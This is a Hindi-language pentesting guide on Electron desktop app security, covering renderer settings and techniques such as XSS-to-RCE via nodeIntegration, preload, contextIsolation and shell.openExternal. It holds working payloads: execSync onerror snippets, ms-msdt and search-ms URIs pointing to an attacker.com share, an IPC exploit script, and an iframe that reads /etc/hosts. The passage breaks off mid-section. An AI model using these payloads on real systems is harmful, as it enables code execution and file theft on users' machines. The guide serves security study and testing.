# <span class="translation-source-anchor" id="electron-desktop-apps"></span>Electron डेस्कटॉप ऐप्स

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="introduction"></span>परिचय

Electron एक विशेषाधिकार-प्राप्त **Node.js** मुख्य प्रोसेस को **Chromium** रेंडरर प्रोसेस के साथ जोड़ता है। Electron वेब ब्राउज़र नहीं है: एप्लिकेशन कोड जानबूझकर फ़ाइल सिस्टम और शेल तक पहुँच जैसी क्षमताएँ उपलब्ध करा सकता है, इसलिए अविश्वसनीय सामग्री लोड करते समय सामान्य वेबसाइट की तुलना में अधिक सख़्त सुरक्षा सीमाएँ बनाना आवश्यक है।<sup>[[21]](#references)</sup>

Electron एप्लिकेशन का कोड आम तौर पर `.asar` आर्काइव में पैक किया जाता है। स्रोत कोड की समीक्षा करने से पहले उसे एक्सट्रैक्ट करें:

```bash
npx asar extract app.asar destfolder #Extract everything
npx asar extract-file app.asar main.js #Extract just a file
```

एप्लिकेशन का `package.json` उसका मुख्य प्रवेश बिंदु निर्दिष्ट करता है। वह फ़ाइल आम तौर पर renderer विंडो बनाती है और उनकी सुरक्षा-संवेदनशील `webPreferences` सेट करती है।

```json
{
  "name": "standard-notes",
  "main": "./app/index.js",
```

Electron में दो प्रमुख प्रकार के process होते हैं:

- Main Process (जिसके पास NodeJS की पूर्ण पहुँच होती है)
- Renderer Process (सुरक्षा कारणों से जिसकी NodeJS तक पहुँच सीमित होनी चाहिए)

![Electron Desktop Apps - परिचय: Renderer Process (सुरक्षा कारणों से जिसकी NodeJS तक पहुँच सीमित होनी चाहिए)](<../../images/image (182).png>)

एक **renderer process** ऐसी browser window होती है जो किसी फ़ाइल को लोड करती है:<sup>[[3]](#references)</sup>

```javascript
const { BrowserWindow } = require("electron")
let win = new BrowserWindow()

//Open Renderer Process
win.loadURL(`file://path/to/index.html`)
```

**मुख्य प्रक्रिया** प्रत्येक रेंडरर प्रक्रिया को कॉन्फ़िगर करती है, आम तौर पर `BrowserWindow` बनाते समय। सुरक्षित सेटिंग्स इस संभावना को कम करती हैं कि रेंडरर से समझौता होने पर नेटिव कोड चलाया जा सके, लेकिन वे अविश्वसनीय सामग्री को अपने आप सुरक्षित नहीं बनातीं।<sup>[[21]](#references)[[22]](#references)</sup>

कम-से-कम इन रेंडरर सेटिंग्स की समीक्षा करें:<sup>[[22]](#references)</sup>

- **`nodeIntegration`** डिफ़ॉल्ट रूप से `false` होता है। इसे सक्षम करने से रेंडरर JavaScript को Node.js APIs तक पहुँच मिलती है और उस रेंडरर का sandbox भी अक्षम हो जाता है।
- **`contextIsolation`** डिफ़ॉल्ट रूप से `true` होता है। यह पेज के JavaScript context को preload scripts और Electron के आंतरिक घटकों द्वारा उपयोग किए जाने वाले context से अलग रखता है।
- **`preload`** के लिए कोई डिफ़ॉल्ट path नहीं होता। कॉन्फ़िगर की गई preload script पेज की scripts से पहले चलती है और `contextBridge` के माध्यम से सीमित दायरे वाले APIs उपलब्ध करा सकती है।
- **`sandbox`** Electron 20 से डिफ़ॉल्ट रूप से `true` है। यह ऑपरेटिंग सिस्टम के संसाधनों तक रेंडरर की पहुँच सीमित करता है; `nodeIntegration: true` सेट करने से यह अक्षम हो जाता है।
- **`nodeIntegrationInWorker`** डिफ़ॉल्ट रूप से `false` होता है और Web Workers में Node.js एकीकरण को नियंत्रित करता है।
- **`nodeIntegrationInSubFrames`** डिफ़ॉल्ट रूप से `false` होता है।
  - यदि **`nodeIntegration`** **सक्षम** है, तो इससे Electron एप्लिकेशन के भीतर **iframes में लोड किए गए** वेब पेजों में **Node.js APIs** का उपयोग किया जा सकेगा।
  - यदि **`nodeIntegration`** **अक्षम** है, तो preload scripts iframe में लोड होंगी

कॉन्फ़िगरेशन का उदाहरण:

```javascript
const mainWindowOptions = {
  title: "Discord",
  backgroundColor: getBackgroundColor(),
  width: DEFAULT_WIDTH,
  height: DEFAULT_HEIGHT,
  minWidth: MIN_WIDTH,
  minHeight: MIN_HEIGHT,
  transparent: false,
  frame: false,
  resizable: true,
  show: isVisible,
  webPreferences: {
    blinkFeatures: "EnumerateDevices,AudioOutputDevices",
    nodeIntegration: false,
    contextIsolation: false,
    sandbox: false,
    nodeIntegrationInSubFrames: false,
    preload: _path2.default.join(__dirname, "mainScreenPreload.js"),
    nativeWindowOpen: true,
    enableRemoteModule: false,
    spellcheck: true,
  },
}
```

कुछ **RCE payloads** [यहाँ](https://7as.es/electron/nodeIntegration_rce.txt) से हैं:<sup>[[7]](#references)</sup>

```html
Example Payloads (Windows):
<img
  src="x"
  onerror="alert(require('child_process').execSync('calc').toString());" />

Example Payloads (Linux & MacOS):
<img
  src="x"
  onerror="alert(require('child_process').execSync('gnome-calculator').toString());" />
<img
  src="x"
  onerror="alert(require('child_process').execSync('/System/Applications/Calculator.app/Contents/MacOS/Calculator').toString());" />
<img
  src="x"
  onerror="alert(require('child_process').execSync('id').toString());" />
<img
  src="x"
  onerror="alert(require('child_process').execSync('ls -l').toString());" />
<img
  src="x"
  onerror="alert(require('child_process').execSync('uname -a').toString());" />
```

### <span class="translation-source-anchor" id="popup-handling-in-embedded-previews"></span>एम्बेड किए गए प्रीव्यू में पॉपअप का प्रबंधन

जब कोई Electron ऐप स्क्रिप्ट चलाने में सक्षम HTML को एम्बेड करता है और `window.open` को केवल प्रीव्यू में पैच करता है, तो नया बनाया गया चाइल्ड फ़्रेम अब भी बिना संशोधन वाला पॉपअप API उपलब्ध करा सकता है। रिपोर्ट किए गए ChatGPT Classic क्लाइंट में, उस कॉल ने उपयोगकर्ता के किसी जेस्चर के बिना पॉपअप खोल दिया। यह उस क्लाइंट तक सीमित था, और बाद में प्रीव्यू को ठीक कर दिया गया। सैंडबॉक्स की पूर्वापेक्षाओं और उदाहरण के लिए [चाइल्ड-फ़्रेम पॉपअप तकनीक](../../pentesting-web/xss-cross-site-scripting/iframes-in-xss-and-csp.md#child-frame-popup-api-bypasses-a-patched-wrapper) देखें।<sup>[[26]](#references)</sup>

### <span class="translation-source-anchor" id="capture-traffic"></span>ट्रैफ़िक कैप्चर करें

start-main कॉन्फ़िगरेशन बदलें और इस तरह किसी प्रॉक्सी का उपयोग जोड़ें:

```javascript
"start-main": "electron ./dist/main/main.js --proxy-server=127.0.0.1:8080 --ignore-certificateerrors",
```

## <span class="translation-source-anchor" id="static-asar-to-native-boundary-tracing-with-rea"></span>REA के साथ ASAR से नेटिव कोड तक की सीमा का स्टैटिक विश्लेषण

**REA** किसी ASAR या निकाली गई एप्लिकेशन डायरेक्टरी को उसका JavaScript बूटस्ट्रैप निष्पादित किए बिना पढ़ सकता है। इसका एप्लिकेशन ग्राफ़ पैकेज एंट्री पॉइंट, बंडल किए गए मॉड्यूल, `BrowserWindow` और प्रीलोड सेटिंग्स, `contextBridge` सदस्य, IPC पंजीकरण, नेटिव ऐड-ऑन अनुरोध और सोर्स-मैप पहचान दर्ज करता है। यह रेंडरर के लिए उपलब्ध किसी क्षमता को विशेषाधिकार प्राप्त मुख्य प्रोसेस के हैंडलर तक ट्रेस करने का शुरुआती बिंदु देता है।<sup>[[23]](#references)[[24]](#references)</sup>

```bash
rea analyze-javascript-application /absolute/path/to/app.asar --json > application-evidence.json
```

किसी literal feature string के लिए, पूरा Evidence record `application` के रूप में पास करें और seed को target में देखे गए किसी seed से बदलें:<sup>[[25]](#references)</sup>

```bash
node --input-type=module -e '
import { readFileSync, writeFileSync } from "node:fs";
const application = JSON.parse(readFileSync("application-evidence.json", "utf8"));
writeFileSync("trace-input.json", JSON.stringify({
  application, seed: { kind: "string", value: "search-result" }, direction: "both"
}));'
rea trace-application-feature ./trace-input.json --json
```

वही `trace_application_feature` वर्कफ़्लो किसी देखे गए literal API member, IPC channel या module को भी seed के रूप में स्वीकार करता है। लौटाए गए source locations के आधार पर परिणामी handler path, validation candidates और native handoff की जाँच करें। renderer का `invoke` केवल उसी सटीक literal channel पर मौजूद एक अद्वितीय `ipcMain.handle`/`handleOnce` candidate से मेल खाता है; इसी तरह `send` के लिए एक अद्वितीय `ipcMain.on`/`once`/`addListener` candidate आवश्यक है। Dynamic या duplicate handlers अनिर्णीत रहते हैं। अनुरोधित `.node` member को सत्यापित native export न मानें; यह निष्कर्ष निकालने से पहले संबंधित Hopper/Ghidra Evidence का artifact digest एक ही होना चाहिए। Static reachability भी यह साबित नहीं करती कि वह path चला था।<sup>[[24]](#references)[[25]](#references)</sup>

renderer-to-main trust boundary और handler validation के लिए, [IPC के ज़रिए Electron contextIsolation RCE](electron-contextisolation-rce-via-ipc.md) देखें।

provider-bound native follow-up के लिए, [रिवर्सिंग टूल और बुनियादी विधियाँ](../../reversing/reversing-tools-basic-methods/#evidence-backed-native-investigation-with-rea) देखें।

## <span class="translation-source-anchor" id="electron-auto-update-attack-surface"></span>Electron auto-update की attack surface

release-feed integrity, rollback, signed-channel confusion और staging-file TOCTOU के लिए, [Electron auto-update की trust boundaries](electron-auto-update-trust-boundaries.md) देखें।

## <span class="translation-source-anchor" id="electron-local-code-injection"></span>Electron में स्थानीय कोड इंजेक्शन

यदि किसी इंस्टॉल किए गए app पर local write या instrumentation access उपलब्ध है, तो ASAR/main-process और V8 snapshot paths के साथ-साथ OS-specific links के लिए [Electron में स्थानीय कोड इंजेक्शन और snapshot से छेड़छाड़](electron-local-code-injection-and-snapshot-tampering.md) देखें।

## RCE: XSS + nodeIntegration

यदि **nodeIntegration** को **on** पर सेट किया गया है, तो कोई web page अपने JavaScript से केवल `require()` को call करके आसानी से Node.js की सुविधाएँ इस्तेमाल कर सकता है। उदाहरण के लिए, Windows पर calc application चलाने का तरीका यह है:

```html
<script>
  require("child_process").exec("calc")
  // or
  top.require("child_process").exec("open /System/Applications/Calculator.app")
</script>
```

<figure><img src="../../images/image (1110).png" alt=""><figcaption></figcaption></figure>

## RCE: preload

इस सेटिंग में निर्दिष्ट स्क्रिप्ट **renderer में अन्य स्क्रिप्ट से पहले लोड होती है**, इसलिए इसे **Node APIs तक असीमित पहुँच** होती है:

```javascript
new BrowserWindow{
  webPreferences: {
    nodeIntegration: false,
    preload: _path2.default.join(__dirname, 'perload.js'),
  }
});
```

इसलिए, स्क्रिप्ट पेजों में node-features एक्सपोर्ट कर सकती है:

```javascript:preload.js
typeof require === "function"
window.runCalc = function () {
  require("child_process").exec("calc")
}
```

```html:index.html
<body>
  <script>
    typeof require === "undefined"
    runCalc()
  </script>
</body>
```

> [!NOTE] > **यदि `contextIsolation` चालू है, तो यह काम नहीं करेगा**

## RCE: XSS + contextIsolation

_**contextIsolation**_ **वेब पेज की scripts और Electron के आंतरिक JavaScript code के बीच अलग-अलग contexts** बनाता है, ताकि एक context में JavaScript code का निष्पादन दूसरे को प्रभावित न करे। RCE की संभावना समाप्त करने के लिए यह एक आवश्यक सुविधा है।

यदि contexts अलग-अलग नहीं हैं, तो हमलावर:

1. **renderer में मनमाना JavaScript निष्पादित** कर सकता है (XSS या बाहरी साइटों पर navigation)
2. preload या Electron के आंतरिक code में उपयोग होने वाली **built-in method को अपने function से बदल** सकता है
3. **बदले गए function** के उपयोग को **trigger** कर सकता है
4. RCE?

ऐसी 2 जगहें हैं जहाँ built-in methods को बदला जा सकता है: preload code में या Electron के आंतरिक code में:


{{#ref}}
electron-contextisolation-rce-via-preload-code.md
{{#endref}}


{{#ref}}
electron-contextisolation-rce-via-electron-internal-code.md
{{#endref}}


{{#ref}}
electron-contextisolation-rce-via-ipc.md
{{#endref}}

### <span class="translation-source-anchor" id="bypass-click-event"></span>click event को bypass करना

यदि किसी link पर click करने पर प्रतिबंध लागू होते हैं, तो आप सामान्य left click के बजाय **middle click करके** उन्हें bypass कर सकते हैं

```javascript
window.addEventListener('click', (e) => {
```

## <span class="translation-source-anchor" id="rce-via-shellopenexternal"></span>shell.openExternal के ज़रिए RCE

इन उदाहरणों के बारे में अधिक जानकारी के लिए [https://shabarkin.medium.com/1-click-rce-in-electron-applications-79b52e1fe8b8](https://shabarkin.medium.com/1-click-rce-in-electron-applications-79b52e1fe8b8) और [https://benjamin-altpeter.de/shell-openexternal-dangers/](https://benjamin-altpeter.de/shell-openexternal-dangers/) देखें<sup>[[8]](#references)[[9]](#references)</sup>

Electron डेस्कटॉप एप्लिकेशन को डिप्लॉय करते समय, `nodeIntegration` और `contextIsolation` के लिए सही सेटिंग्स सुनिश्चित करना अत्यंत महत्वपूर्ण है। यह स्थापित है कि ये सेटिंग्स लागू होने पर preload scripts या main process से Electron के native code को लक्षित करने वाले **क्लाइंट-साइड रिमोट कोड एक्ज़ीक्यूशन (RCE)** को प्रभावी रूप से रोका जा सकता है।

जब कोई उपयोगकर्ता लिंक के साथ इंटरैक्ट करता है या नई विंडो खोलता है, तो विशिष्ट event listeners ट्रिगर होते हैं, जो एप्लिकेशन की सुरक्षा और कार्यक्षमता के लिए महत्वपूर्ण हैं:

```javascript
webContents.on("new-window", function (event, url, disposition, options) {}
webContents.on("will-navigate", function (event, url) {}
```

ये listeners एप्लिकेशन का अपना **business logic** लागू करने के लिए **desktop application द्वारा override किए जाते हैं**। एप्लिकेशन यह तय करता है कि जिस लिंक पर नेविगेट किया जा रहा है, उसे एप्लिकेशन के भीतर खोला जाए या किसी बाहरी web browser में। यह निर्णय आम तौर पर `openInternally` फ़ंक्शन के ज़रिए लिया जाता है। यदि यह फ़ंक्शन `false` लौटाता है, तो लिंक को `shell.openExternal` फ़ंक्शन का उपयोग करके बाहरी browser में खोला जाता है।

**यहाँ एक सरल pseudocode दिया गया है:**

![https://miro.medium.com/max/1400/1*iqX26DMEr9RF7nMC1ANMAA.png](<../../images/image (261).png>)

![https://miro.medium.com/max/1400/1*ZfgVwT3X1V_UfjcKaAccag.png](<../../images/image (963).png>)

Electron JS की सुरक्षा संबंधी सर्वोत्तम प्रथाएँ `openExternal` फ़ंक्शन को अविश्वसनीय सामग्री देने से मना करती हैं, क्योंकि विभिन्न प्रोटोकॉल के माध्यम से इससे RCE हो सकता है। ऑपरेटिंग सिस्टम अलग-अलग प्रोटोकॉल का समर्थन करते हैं जो RCE ट्रिगर कर सकते हैं। इस विषय पर विस्तृत उदाहरणों और आगे की व्याख्या के लिए [यह संसाधन](https://positive.security/blog/url-open-rce#windows-10-19042) देखें, जिसमें इस भेद्यता का फायदा उठा सकने वाले Windows प्रोटोकॉल के उदाहरण शामिल हैं।<sup>[[10]](#references)</sup>

macos में, `openExternal` फ़ंक्शन का फायदा उठाकर मनमानी कमांड चलाई जा सकती हैं, जैसे `shell.openExternal('file:///System/Applications/Calculator.app')` में।

**Windows प्रोटोकॉल के दुरुपयोग के उदाहरणों में शामिल हैं:**

```html
<script>
  window.open(
    "ms-msdt:id%20PCWDiagnostic%20%2Fmoreoptions%20false%20%2Fskip%20true%20%2Fparam%20IT_BrowseForFile%3D%22%5Cattacker.comsmb_sharemalicious_executable.exe%22%20%2Fparam%20IT_SelectProgram%3D%22NotListed%22%20%2Fparam%20IT_AutoTroubleshoot%3D%22ts_AUTO%22"
  )
</script>

<script>
  window.open(
    "search-ms:query=malicious_executable.exe&crumb=location:%5C%5Cattacker.com%5Csmb_share%5Ctools&displayname=Important%20update"
  )
</script>

<script>
  window.open(
    "ms-officecmd:%7B%22id%22:3,%22LocalProviders.LaunchOfficeAppForResult%22:%7B%22details%22:%7B%22appId%22:5,%22name%22:%22Teams%22,%22discovered%22:%7B%22command%22:%22teams.exe%22,%22uri%22:%22msteams%22%7D%7D,%22filename%22:%22a:/b/%2520--disable-gpu-sandbox%2520--gpu-launcher=%22C:%5CWindows%5CSystem32%5Ccmd%2520/c%2520ping%252016843009%2520&&%2520%22%22%7D%7D"
  )
</script>
```

## <span class="translation-source-anchor" id="rce-webviewtag--vulnerable-preload-ipc--shellopenexternal"></span>RCE: webviewTag + असुरक्षित preload IPC + shell.openExternal

यह भेद्यता **[इस रिपोर्ट](https://flatt.tech/research/posts/escaping-electron-isolation-with-obsolete-feature/)** में मिल सकती है।<sup>[[11]](#references)</sup>

**webviewTag** एक **अप्रचलित सुविधा** है जो **renderer process** में **NodeJS** के उपयोग की अनुमति देती है। इसे अक्षम कर देना चाहिए, क्योंकि यह preload context के भीतर इस तरह की script लोड करने देती है:

```xml
<webview src="https://example.com/" preload="file://malicious.example/test.js"></webview>
```

इसलिए, कोई हमलावर जो किसी भी मनचाहे पेज को लोड करने में सफल हो जाए, उस टैग का उपयोग करके **किसी भी मनचाही preload script को लोड कर सकता है**।

इसके बाद, इस preload script का दुरुपयोग **कमज़ोर IPC service (`skype-new-window`)** को कॉल करने के लिए किया गया, जो RCE प्राप्त करने के लिए **`shell.openExternal`** को कॉल कर रही थी:

```javascript
(async() => {
    const { ipcRenderer } = require("electron");
    await ipcRenderer.invoke("skype-new-window", "https://example.com/EXECUTABLE_PATH");
    setTimeout(async () => {
        const username = process.execPath.match(/C:\\Users\\([^\\]+)/);
        await ipcRenderer.invoke("skype-new-window", `file:///C:/Users/${username[1]}/Downloads/EXECUTABLE_NAME`);
    }, 5000);
})();
```

## <span class="translation-source-anchor" id="reading-internal-files-xss--contextisolation"></span>आंतरिक फ़ाइलें पढ़ना: XSS + contextIsolation

**`contextIsolation` को अक्षम करने से `<iframe>` की तरह `<webview>` टैग का उपयोग संभव हो जाता है**, जिससे स्थानीय फ़ाइलें पढ़ी जा सकती हैं और उनका डेटा बाहर भेजा जा सकता है। दिया गया उदाहरण दिखाता है कि आंतरिक फ़ाइलों की सामग्री पढ़ने के लिए इस भेद्यता का फायदा कैसे उठाया जाए:<sup>[[2]](#references)</sup>

![RCE: webviewTag + असुरक्षित preload IPC + shell.openExternal - आंतरिक फ़ाइलें पढ़ना: XSS + contextIsolation: contextIsolation को अक्षम करने से टैग का उपयोग संभव हो जाता है, की तरह, ताकि...](<../../images/1 u1jdRYuWAEVwJmf_F2ttJg (1).png>)

इसके अलावा, **आंतरिक फ़ाइल पढ़ने** का एक और तरीका बताया गया है, जो Electron डेस्कटॉप ऐप में स्थानीय फ़ाइलें पढ़ने की एक गंभीर भेद्यता को उजागर करता है। इसमें ऐप की भेद्यता का फायदा उठाने और डेटा बाहर भेजने के लिए एक स्क्रिप्ट इंजेक्ट की जाती है:

```html
<br /><br /><br /><br />
<h1>
  pwn<br />
  <iframe onload="j()" src="/etc/hosts">xssxsxxsxs</iframe>
  <script type="text/javascript">
    function j() {
      alert(
        "pwned contents of /etc/hosts :\n\n " +
          frames[0].document.body.innerText
      )
    }
  </script>
</h1>
```

## <span class="translation-source-anchor" id="rce-xss--old-chromium"></span>**RCE: XSS + पुराना Chromium**

अगर एप्लिकेशन के साथ शामिल **Chromium** का संस्करण पुराना है और उसमें ज्ञात कमजोरियाँ हैं, तो उसका फ़ायदा उठाकर XSS को RCE में बदलना संभव हो सकता है।<sup>[[20]](#references)</sup>\
आप इस **तकनीकी विवरण** में एक उदाहरण देख सकते हैं: [https://blog.electrovolt.io/posts/discord-rce/](https://blog.electrovolt.io/posts/discord-rce/)<sup>[[12]](#references)</sup>

## <span class="translation-source-anchor" id="xss-phishing-via-internal-url-regex-bypass"></span>**Internal URL regex bypass के ज़रिए XSS फ़िशिंग**

अगर आपको XSS मिलती है, लेकिन आप **RCE ट्रिगर नहीं कर सकते या आंतरिक फ़ाइलें नहीं चुरा सकते**, तब भी आप **फ़िशिंग के ज़रिए क्रेडेंशियल चुराने** की कोशिश कर सकते हैं।<sup>[[1]](#references)</sup>

सबसे पहले, फ्रंटएंड कोड की जाँच करें ताकि पता चले कि नया URL खोलने पर क्या होता है:

```javascript
webContents.on("new-window", function (event, url, disposition, options) {} // opens the custom openInternally function (it is declared below)
webContents.on("will-navigate", function (event, url) {}                    // opens the custom openInternally function (it is declared below)
```

**`openInternally`** को किया गया कॉल तय करता है कि प्लेटफ़ॉर्म का लिंक **डेस्कटॉप विंडो** में खुलेगा या किसी तृतीय-पक्ष संसाधन का लिंक सिस्टम ब्राउज़र में खुलेगा।

अगर फ़ंक्शन के URL allowlist regex को बायपास किया जा सके—उदाहरण के लिए, क्योंकि hostname में डॉट्स को escape नहीं किया गया था—तो हमलावर XSS का दुरुपयोग करके अपने नियंत्रण वाले इन्फ्रास्ट्रक्चर पर क्रेडेंशियल माँगने वाला एक विश्वसनीय दिखने वाला प्रॉम्प्ट खोल सकता है:

```html
<script>
  window.open("<http://subdomainagoogleq.com/index.html>")
</script>
```

## <span class="translation-source-anchor" id="file-protocol"></span>`file://` प्रोटोकॉल

जैसा कि [Electron सुरक्षा मार्गदर्शिका](https://www.electronjs.org/docs/latest/tutorial/security#18-avoid-usage-of-the-file-protocol-and-prefer-usage-of-custom-protocols) में बताया गया है, **`file://`** पर चलने वाले पेजों को फ़ाइलों तक व्यापक पहुँच मिलती है। इसलिए, उपयोगकर्ता की मशीन से **मनमानी फ़ाइलें लोड करने के लिए XSS का उपयोग किया जा सकता है**। सही ढंग से डिज़ाइन किया गया **कस्टम प्रोटोकॉल** पहुँच को फ़ाइलों के एक विशिष्ट समूह तक सीमित कर सकता है।<sup>[[21]](#references)</sup>

डेस्कटॉप असिस्टेंट के प्रीव्यू में worker-context से जुड़ी फ़ाइल-स्कोप पाबंदी को बायपास करने के एक अलग तरीके के लिए, [AI असिस्टेंट के एम्बेडेड ब्राउज़र की विश्वास सीमाएँ](../../AI/AI-Embedded-Browser-Trust-Boundaries.md#worker-context-bypass-of-a-local-previews-file-scope) देखें।

## <span class="translation-source-anchor" id="remote-module"></span>Remote मॉड्यूल

Electron Remote मॉड्यूल **renderer प्रक्रियाओं को main process APIs तक पहुँचने** देता है, जिससे Electron एप्लिकेशन के भीतर संचार संभव होता है। हालाँकि, इस मॉड्यूल को सक्षम करने से गंभीर सुरक्षा जोखिम पैदा होते हैं। यह एप्लिकेशन की attack surface बढ़ाता है, जिससे वह cross-site scripting (XSS) हमलों जैसी कमजोरियों के प्रति अधिक संवेदनशील हो जाता है।

> [!TIP]
> हालाँकि **remote** मॉड्यूल main process के कुछ APIs को renderer प्रक्रियाओं के लिए उपलब्ध कराता है, केवल इन घटकों का दुरुपयोग करके RCE हासिल करना आसान नहीं है। फिर भी, ये घटक संवेदनशील जानकारी उजागर कर सकते हैं।

> [!WARNING]
> कई ऐप जो अब भी remote मॉड्यूल का उपयोग करते हैं, उसे इस तरह उपयोग करते हैं कि renderer प्रक्रिया में **NodeIntegration को सक्षम करना आवश्यक होता है**, जो **बहुत बड़ा सुरक्षा जोखिम** है।

Electron का अंतर्निहित `remote` मॉड्यूल पहले deprecated हुआ और फिर हटा दिया गया; जिन एप्लिकेशन को अब भी इसके मॉडल की आवश्यकता है, वे अलग `@electron/remote` पैकेज का उपयोग कर सकते हैं। सुरक्षा और प्रदर्शन पर पड़ने वाले प्रभावों के कारण, अविश्वसनीय renderer प्रक्रियाओं को remote-जैसी क्षमताएँ उपलब्ध कराने से बचें।

`@electron/remote` का उपयोग करने के लिए, इसे पहले **main process में initialize करना आवश्यक है**:

```javascript
const remoteMain = require('@electron/remote/main')
remoteMain.initialize()
[...]
function createMainWindow() {
  mainWindow = new BrowserWindow({
  [...]
  })
  remoteMain.enable(mainWindow.webContents)
```

इसके बाद renderer process मॉड्यूल से ऑब्जेक्ट import कर सकता है:

```javascript
import { dialog, getCurrentWindow } from '@electron/remote'
```

**[ब्लॉग पोस्ट](https://blog.doyensec.com/2021/02/16/electron-apis-misuse.html)** में remote module के **`app`** ऑब्जेक्ट द्वारा उपलब्ध कराए गए कुछ दिलचस्प **फ़ंक्शन** बताए गए हैं:<sup>[[6]](#references)</sup>

- **`app.relaunch([options])`**  
   - मौजूदा instance से **बाहर निकलकर** और नया instance **शुरू करके** एप्लिकेशन को **पुनः शुरू करता है**। **ऐप अपडेट** या **स्टेट में बड़े बदलावों** के लिए उपयोगी है।
- **`app.setAppLogsPath([path])`**  
   - **ऐप लॉग** संग्रहीत करने के लिए डायरेक्टरी **निर्धारित करता है** या **बनाता है**। लॉग को **`app.getPath()`** या **`app.setPath(pathName, newPath)`** का उपयोग करके **प्राप्त** या **संशोधित** किया जा सकता है।
- **`app.setAsDefaultProtocolClient(protocol[, path, args])`**  
   - मौजूदा executable को किसी निर्दिष्ट **प्रोटोकॉल** के लिए **डिफ़ॉल्ट हैंडलर** के रूप में **रजिस्टर करता है**। ज़रूरत पड़ने पर आप **कस्टम पाथ** और **आर्ग्युमेंट्स** दे सकते हैं।
- **`app.setUserTasks(tasks)`**  
   - **Jump List** में **Tasks श्रेणी** के अंतर्गत टास्क **जोड़ता है** (Windows पर)। हर टास्क यह नियंत्रित कर सकता है कि ऐप कैसे **शुरू होता है** या कौन-से **आर्ग्युमेंट्स** पास किए जाते हैं।
- **`app.importCertificate(options, callback)`**  
   - सिस्टम के **सर्टिफ़िकेट स्टोर** में **PKCS#12 सर्टिफ़िकेट** **इम्पोर्ट करता है** (केवल Linux पर)। परिणाम को संभालने के लिए **callback** का उपयोग किया जा सकता है।
- **`app.moveToApplicationsFolder([options])`**  
   - एप्लिकेशन को **Applications फ़ोल्डर** में **ले जाता है** (macOS पर)। इससे Mac उपयोगकर्ताओं के लिए **मानक इंस्टॉलेशन** सुनिश्चित करने में मदद मिलती है।
- **`app.setJumpList(categories)`**  
   - **Windows** पर **कस्टम Jump List** को **सेट करता है** या **हटाता है**। उपयोगकर्ता को टास्क किस तरह दिखाई दें, इसे व्यवस्थित करने के लिए आप **श्रेणियाँ** निर्दिष्ट कर सकते हैं।
- **`app.setLoginItemSettings(settings)`**  
   - **लॉगिन** पर कौन-से **executable** अपने **विकल्पों** के साथ शुरू होंगे, यह **कॉन्फ़िगर करता है** (केवल macOS और Windows पर)।
  
उदाहरण:

```javascript
Native.app.relaunch({args: [], execPath: "/System/Applications/Calculator.app/Contents/MacOS/Calculator"});
Native.app.exit()
```

## <span class="translation-source-anchor" id="systempreferences-module"></span>systemPreferences मॉड्यूल

Electron में सिस्टम प्राथमिकताओं तक पहुँचने और **सिस्टम इवेंट भेजने** के लिए **प्राथमिक API**। **subscribeNotification**, **subscribeWorkspaceNotification**, **getUserDefault**, और **setUserDefault** जैसे तरीके सभी इस मॉड्यूल **का हिस्सा हैं**।

**उपयोग का उदाहरण:**

```javascript
const { systemPreferences } = require('electron');

// Subscribe to a specific notification
systemPreferences.subscribeNotification('MyCustomNotification', (event, userInfo) => {
  console.log('Received custom notification:', userInfo);
});

// Get a user default key from macOS
const recentPlaces = systemPreferences.getUserDefault('NSNavRecentPlaces', 'array');
console.log('Recent Places:', recentPlaces);
```

### **subscribeNotification / subscribeWorkspaceNotification**

* NSDistributedNotificationCenter का उपयोग करके **नेटिव macOS सूचनाओं** को **सुनता है**।  
* **macOS Catalina से पहले**, CFNotificationCenterAddObserver को **nil** देकर आप **सभी** वितरित नोटिफ़िकेशन सुन सकते थे।  
* **Catalina / Big Sur के बाद**, sandboxed ऐप्स अब भी नोटिफ़िकेशन को **नाम से** पंजीकृत करके **कई इवेंट्स** (उदाहरण के लिए, **स्क्रीन लॉक/अनलॉक**, **वॉल्यूम माउंट**, **नेटवर्क गतिविधि** आदि) की **सदस्यता ले सकते हैं**।

### **getUserDefault / setUserDefault**

* **NSUserDefaults** के साथ **इंटरफ़ेस** करता है, जो macOS पर **एप्लिकेशन** या **वैश्विक** प्राथमिकताएँ संग्रहीत करता है।
    
* **getUserDefault**, **हाल की फ़ाइलों के स्थान** या **उपयोगकर्ता की भौगोलिक स्थिति** जैसी संवेदनशील जानकारी **प्राप्त कर सकता है**।
    
* **setUserDefault** इन प्राथमिकताओं को **बदल सकता है**, जिससे किसी ऐप की **कॉन्फ़िगरेशन** प्रभावित हो सकती है।
    
* **पुराने Electron संस्करणों** (v8.3.0 से पहले) में, NSUserDefaults का केवल **standard suite** ही **उपलब्ध था**।

## Shell.showItemInFolder

यह फ़ंक्शन दी गई फ़ाइल को फ़ाइल मैनेजर में दिखाता है। प्रभावित प्लेटफ़ॉर्म और संस्करणों पर, इस क्रिया से **फ़ाइल अपने-आप निष्पादित हो सकती थी**।

अधिक जानकारी के लिए [https://blog.doyensec.com/2021/02/16/electron-apis-misuse.html](https://blog.doyensec.com/2021/02/16/electron-apis-misuse.html) देखें<sup>[[6]](#references)</sup>

## Content Security Policy

Electron ऐप्स में **XSS हमलों को रोकने के लिए** एक **Content Security Policy (CSP)** होनी चाहिए। **CSP** एक **सुरक्षा मानक** है, जो ब्राउज़र में **अविश्वसनीय कोड** के **निष्पादन** को **रोकने** में मदद करता है।

इसे आम तौर पर **`main.js`** फ़ाइल में या **`index.html`** टेम्पलेट में, CSP को **meta tag** के भीतर रखकर **कॉन्फ़िगर किया जाता है**।

अधिक जानकारी के लिए देखें:


{{#ref}}
../../pentesting-web/content-security-policy-csp-bypass/README.md
{{#endref}}


## <span class="translation-source-anchor" id="rce-webview-csp--postmessage-trust--local-file-loading-vs-code-163"></span>RCE: Webview CSP + postMessage trust + स्थानीय फ़ाइल लोडिंग (VS Code 1.63)

इस वास्तविक हमले की श्रृंखला ने Visual Studio Code 1.63 (CVE-2021-43908) को प्रभावित किया और दिखाया कि CSP, postMessage और scheme handlers के गलत कॉन्फ़िगर होने पर webview में markdown से उत्पन्न एक XSS को पूर्ण RCE तक कैसे बढ़ाया जा सकता है। सार्वजनिक PoC: https://github.com/Sudistark/vscode-rce-electrovolt<sup>[[13]](#references)</sup>

हमले की श्रृंखला का अवलोकन
- webview CSP के ज़रिए पहला XSS: उत्पन्न CSP में `style-src 'self' 'unsafe-inline'` शामिल था, जिससे `vscode-webview://` संदर्भ में inline/style-आधारित injection संभव हुआ। Payload ने लक्षित webview का extensionId बाहर भेजने के लिए `/stealID` को beacon भेजा।
- लक्षित webview URL बनाना: लीक हुए ID का उपयोग करके `vscode-webview://<extensionId>/.../<publicUrl>` बनाना।
